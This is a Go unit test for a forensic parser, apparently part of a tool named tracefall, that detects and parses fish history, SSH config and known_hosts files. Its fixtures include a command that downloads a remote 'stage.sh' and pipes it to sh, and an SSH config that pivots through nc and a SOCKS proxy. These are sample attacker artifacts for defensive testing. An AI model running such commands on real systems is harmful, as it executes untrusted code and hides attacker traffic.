package linuxshell

import (
	"os"
	"path/filepath"
	"testing"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestLinuxShell_FishAndSSHConfig(t *testing.T) {
	p := New()
	if !p.Detect("home/ops/.local/share/fish/fish_history") {
		t.Fatal("expected fish_history to be detected")
	}
	if !p.Detect("root/.ssh/config") {
		t.Fatal("expected root/.ssh/config to be detected")
	}
	if !p.Detect("home/ops/.ssh/known_hosts") {
		t.Fatal("expected known_hosts to be detected")
	}
	if p.Detect("home/ops/.bash_history") || p.Detect("home/ops/.zsh_history") {
		t.Fatal("must not collide with bashhistory@1 files")
	}

	dir := t.TempDir()

	// 1. Fish history
	fishPath := filepath.Join(dir, "fish_history")
	fishData := "- cmd: curl -fsSL http://198.51.100.10/stage.sh | sh\n  when: 1770715200\n- cmd: ls -la /etc\n  when: 1770715260\n"
	if !p.ConfirmContent([]byte(fishData)) {
		t.Fatal("expected fish_history content confirmation")
	}
	if err := os.WriteFile(fishPath, []byte(fishData), 0600); err != nil {
		t.Fatal(err)
	}
	resFish, err := p.ParseWithContext(fishPath, parsers.ParseContext{
		EvidencePath: "home/ops/.local/share/fish/fish_history",
	})
	if err != nil || len(resFish.Events) != 2 {
		t.Fatalf("Parse fish_history failed: len=%d err=%v", len(resFish.Events), err)
	}
	if resFish.Events[0].User != "ops" || resFish.Events[0].Timestamp.IsZero() || resFish.Events[0].EventType != model.EventLinuxShellCommand {
		t.Fatalf("unexpected fish event: %+v", resFish.Events[0])
	}

	// 2. SSH config with DynamicForward + ProxyCommand
	cfgPath := filepath.Join(dir, "config")
	cfgData := "Host pivot-db\n  HostName 192.0.2.50\n  DynamicForward 1080\n  ProxyCommand nc -X 5 -x 198.51.100.9:9050 %h %p\n"
	if !p.ConfirmContent([]byte(cfgData)) {
		t.Fatal("expected ssh config content confirmation")
	}
	if err := os.WriteFile(cfgPath, []byte(cfgData), 0600); err != nil {
		t.Fatal(err)
	}
	resCfg, err := p.ParseWithContext(cfgPath, parsers.ParseContext{
		EvidencePath: "root/.ssh/config",
	})
	if err != nil || len(resCfg.Events) != 3 {
		t.Fatalf("Parse ssh config failed: len=%d err=%v", len(resCfg.Events), err)
	}
	if resCfg.Events[0].User != "root" || resCfg.Events[0].NetworkDest != "192.0.2.50" {
		t.Fatalf("unexpected ssh config event: %+v", resCfg.Events[0])
	}

	// 3. SSH known_hosts
	khPath := filepath.Join(dir, "known_hosts")
	khData := "192.0.2.77 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKeyMaterialOnly\n"
	if !p.ConfirmContent([]byte(khData)) {
		t.Fatal("expected known_hosts content confirmation")
	}
	if err := os.WriteFile(khPath, []byte(khData), 0600); err != nil {
		t.Fatal(err)
	}
	resKH, err := p.ParseWithContext(khPath, parsers.ParseContext{
		EvidencePath: "home/ops/.ssh/known_hosts",
	})
	if err != nil || len(resKH.Events) != 1 || resKH.Events[0].NetworkDest != "192.0.2.77" {
		t.Fatalf("Parse known_hosts failed: evs=%+v err=%v", resKH.Events, err)
	}
}
